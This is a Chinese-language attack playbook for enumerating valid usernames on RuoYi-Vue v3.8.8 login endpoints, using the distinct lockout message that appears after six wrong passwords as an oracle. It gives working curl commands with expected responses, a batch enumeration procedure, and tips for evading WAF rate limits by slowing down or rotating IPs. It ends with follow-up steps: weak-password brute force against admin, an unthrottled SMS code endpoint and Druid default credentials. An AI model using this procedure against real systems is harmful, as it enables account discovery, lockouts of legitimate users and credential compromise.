# RuoYi-Vue 登录接口用户名枚举（锁定文案差异 oracle）

## 适用范围
RuoYi-Vue 前后端分离版（接口前缀 `/prod-api`），v3.8.8 实测。依赖登录失败计数锁定机制：`maxRetryCount=5`、锁定时长 10 分钟，且 `captchaEnabled=false`（无验证码）。存在账号的密码错误会计入 Redis 计数器 `pwd_err_cnt:<username>`，不存在账号不计数。

## 前置条件
- 无（`captchaEnabled=false`，登录接口无需验证码/登录态/签名）。
- 目标登录入口：`POST {TARGET}/prod-api/login`，`Content-Type: application/json`。

## 请求与判据

### 1) 不存在用户基线（统一文案，不出现锁定文案）
```bash
curl -sS -k -X POST https://TARGET/prod-api/login \
  -H "Content-Type: application/json" \
  -d '{"username":"nonexistent_zz999","password":"x"}'
# → {"msg":"用户不存在/密码错误","code":510}
```

### 2) 存在用户：连打 6 次错误密码，第 6 次起出现锁定专属文案
```bash
for i in 1 2 3 4 5 6; do
  curl -sS -k -X POST https://TARGET/prod-api/login \
    -H "Content-Type: application/json" \
    -d '{"username":"admin","password":"wrong'$i'"}'
done
# 前 5 次均 → {"msg":"用户不存在/密码错误","code":510}
# 第 6 次起 → {"msg":"密码输入错误5次，帐户锁定10分钟","code":510}
```

### 3) 判定（存在性 oracle）
- 恒返回「用户不存在/密码错误」→ 用户名不存在。
- 出现「密码输入错误5次，帐户锁定10分钟」→ 用户名存在（且已被锁）。

## 批量枚举
对候选用户名逐一遍历，每个候选连打 6 次；命中锁定专属文案者即为真实账号。实测 30 个候选用户名仅 admin 命中锁定文案，其余全部返回统一文案。

## 常见失败原因
- 目标 `captchaEnabled=true`：登录需先过验证码，本 oracle 失效（需先做验证码识别/绕过）。
- 目标改了 `maxRetryCount` 或锁定文案：先打一个已知不存在账号确认「统一文案」，再打疑似存在账号看差异，实测阈值不一定是 5。
- 中间有 WAF/风控对高频请求限流：放慢节奏、换出口 IP（锁定计数键是 username 而非 IP，换 IP 不影响计数）。
- 部分二开版本锁定计数键含 IP（如 `pwd_err_cnt:<username>:<ip>`）：此时换 IP 会导致计数清零，需固定出口 IP 连续打满阈值才能触发锁定文案。

## 后续利用方向
确认 admin 存在后：结合已知弱口令字典爆破（注意 10 分钟锁定周期）；该站同源 RuoYi-Vue 实例还观察到短信验证码无频控（registerBySMS）与 Druid 默认凭据，可交叉利用。